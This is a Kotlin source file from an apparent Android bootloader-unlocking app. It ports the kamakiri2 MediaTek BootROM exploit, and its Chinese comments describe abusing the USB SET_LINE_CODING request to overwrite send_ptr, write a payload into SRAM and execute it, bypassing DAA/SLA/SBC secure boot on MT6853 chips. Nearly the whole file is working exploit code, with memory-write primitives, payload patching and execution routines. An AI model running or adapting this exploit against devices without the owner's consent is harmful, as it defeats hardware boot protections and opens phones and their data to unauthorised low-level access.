// ============================================================
// Kamakiri.kt — MTK BROM 漏洞利用（kamakiri2 移植）
// 原理：借 USB SET_LINE_CODING 控制请求改写 BROM 的 send_ptr，
//       把 payload 写进 SRAM 并让 BROM 执行，从而绕过 DAA/SLA/SBC。
// 参考：bkerler/mtkclient Library/Exploit/kamakiri2.py
// MT6853(0x996) 配置：brom_payload_addr=0x100A00 send_ptr=0x10288C
//                    brom_register_access=(0xee6c,0xef24) watchdog=0x10007000
// ============================================================
package com.fastbootunlock.mtk

import android.hardware.usb.UsbDeviceConnection
import android.util.Log

private const val TAG = "Kamakiri"

class Kamakiri(private val conn: UsbDeviceConnection, private val port: AndroidUsbPort) {

    companion object {
        var uiLog: ((String) -> Unit)? = null
        private fun log(m: String) { Log.i(TAG, m); runCatching { uiLog?.invoke(m) } }

        const val BROM_PAYLOAD_ADDR = 0x100A00
        const val SEND_PTR = 0xEA64        // brom_config: send_ptr=(0x10288c,0xea64) → [0][1]
        const val WATCHDOG = 0x10007000
        const val REG_ACCESS_PTR = 0xEF24   // brom_config: brom_register_access=(0xee6c,0xef24) → [0][1]
        const val ACK = 0xA1A2A3A4.toInt()
    }

    private fun be32(v: Int) = byteArrayOf(
        ((v ushr 24) and 0xFF).toByte(), ((v ushr 16) and 0xFF).toByte(),
        ((v ushr 8) and 0xFF).toByte(), (v and 0xFF).toByte())

    private fun le32(v: Int) = byteArrayOf(
        (v and 0xFF).toByte(), ((v ushr 8) and 0xFF).toByte(),
        ((v ushr 16) and 0xFF).toByte(), ((v ushr 24) and 0xFF).toByte())

    /** kamakiri2 原语：往 BROM 内存写 4 字节 */
    private fun kamakiri2(addr: Int): Boolean {
        return try {
            val lc = ByteArray(8)
            val n = conn.controlTransfer(0xA1, 0x25, 0, 0, lc, 0, 8, 2000)
            if (n < 8) log("linecode 读取 $n 字节")
            val buf = ByteArray(9 + 4)
            System.arraycopy(lc, 0, buf, 0, 8)
            buf[8] = 0
            val a = le32(addr)
            System.arraycopy(a, 0, buf, 9, 4)
            val w = conn.controlTransfer(0x21, 0x20, 0, 0, buf, 0, buf.size, 2000)
            conn.controlTransfer(0x80, 0x06, 0x02FF, 0, ByteArray(9), 0, 9, 2000)
            w > 0
        } catch (e: Exception) {
            log("kamakiri2 异常: ${e.message}"); false
        }
    }

    /** 0xDA 寄存器读写 */
    private fun regAccess(address: Int, length: Int, data: ByteArray?, mode: Int): ByteArray? {
        return try {
            port.write(byteArrayOf(0xDA.toByte()))
            if (port.readByteOrNull()?.toInt()?.and(0xFF) != 0xDA) { log("0xDA echo 失败"); return null }
            port.write(be32(mode)); port.readExact(4)
            port.write(be32(address)); port.readExact(4)
            port.write(be32(length)); port.readExact(4)
            val st = port.readExact(2)
            val status = ((st[0].toInt() and 0xFF)) or ((st[1].toInt() and 0xFF) shl 8)
            if (status != 0) { log("regAccess 状态 0x%04X".format(status)); return null }
            var out: ByteArray? = null
            if (mode == 0) out = port.readExact(length) else port.write(data!!.copyOfRange(0, length))
            val st2 = port.readExact(2)
            val s2 = ((st2[0].toInt() and 0xFF)) or ((st2[1].toInt() and 0xFF) shl 8)
            if (s2 != 0) { log("regAccess 二次状态 0x%04X".format(s2)); return null }
            out
        } catch (e: Exception) {
            log("regAccess 异常: ${e.message}"); null
        }
    }

    private fun read32(addr: Int): Int? {
        val b = regAccess(0, 1, null, 0) ?: return null
        for (i in 0 until 3) kamakiri2(REG_ACCESS_PTR + 8 - 3 + i)
        val d = regAccess(addr - 0x40, 4, null, 0) ?: return null
        return ((d[0].toInt() and 0xFF)) or ((d[1].toInt() and 0xFF) shl 8) or
                ((d[2].toInt() and 0xFF) shl 16) or ((d[3].toInt() and 0xFF) shl 24)
    }

    private fun writeMem(addr: Int, data: ByteArray): Boolean {
        regAccess(0, 1, null, 0) ?: log("预热失败（继续）")
        for (i in 0 until 3) kamakiri2(REG_ACCESS_PTR + 8 - 3 + i)
        if (addr < 0x40) { for (i in 0 until 4) kamakiri2(REG_ACCESS_PTR - 6 + (4 - i)) }
        regAccess(addr - 0x40, data.size, data, 1) ?: return false
        return true
    }

    /** 等价于 mtkclient fix_payload：按本机 watchdog/uart 打补丁并 4 字节对齐 */
    fun fixPayload(src: ByteArray, watchdog: Int = WATCHDOG, uart: Int = 0x11002000): ByteArray {
        var p = src.copyOf(src.size)
        if (p.size >= 8) {
            val ua = (p[p.size - 8].toInt() and 0xFF) or ((p[p.size - 7].toInt() and 0xFF) shl 8) or
                    ((p[p.size - 6].toInt() and 0xFF) shl 16) or ((p[p.size - 5].toInt() and 0xFF) shl 24)
            val wd = (p[p.size - 4].toInt() and 0xFF) or ((p[p.size - 3].toInt() and 0xFF) shl 8) or
                    ((p[p.size - 2].toInt() and 0xFF) shl 16) or ((p[p.size - 1].toInt() and 0xFF) shl 24)
            if (wd == 0x10007000) { val b = le32(watchdog); for (i in 0 until 4) p[p.size - 4 + i] = b[i] }
            if (ua == 0x11002000) { val b = le32(uart); for (i in 0 until 4) p[p.size - 8 + i] = b[i] }
        }
        while (p.size % 4 != 0) p += 0
        return p
    }

    /** 发送 payload 并跳到它 */
    fun runPayload(payloadRaw: ByteArray, payloadAddr: Int = BROM_PAYLOAD_ADDR): Boolean {
        val payload = fixPayload(payloadRaw)
        return try {
            log("读取 send_ptr ...")
            val ptr = read32(SEND_PTR + 0x00) ?: run { log("send_ptr 读取失败"); return false }
            log("send_ptr = 0x%08X".format(ptr))
            val ptrSend = ptr + 8

            log("写入 payload ${payload.size} 字节 → 0x%08X".format(payloadAddr))
            if (!writeMem(payloadAddr, payload)) { log("payload 写入失败"); return false }

            log("改写 send_ptr 0x%08X → 0x%08X".format(ptrSend, payloadAddr))
            if (!writeMem(ptrSend, le32(payloadAddr))) { log("send_ptr 改写失败"); return false }

            log("等待 payload ACK ...")
            port.setTimeout(5000)
            try {
                val ack = port.readExact(4)
                val v = ((ack[0].toInt() and 0xFF) shl 24) or ((ack[1].toInt() and 0xFF) shl 16) or
                        ((ack[2].toInt() and 0xFF) shl 8) or (ack[3].toInt() and 0xFF)
                log("ACK = 0x%08X".format(v))
                v == ACK
            } catch (e: Exception) {
                log("ACK 超时: ${e.message}"); false
            } finally { port.setTimeout(MtkTimeouts.MAX_TIMEOUT) }
        } catch (e: Exception) {
            log("runPayload 异常: ${e.message}"); false
        }
    }
}
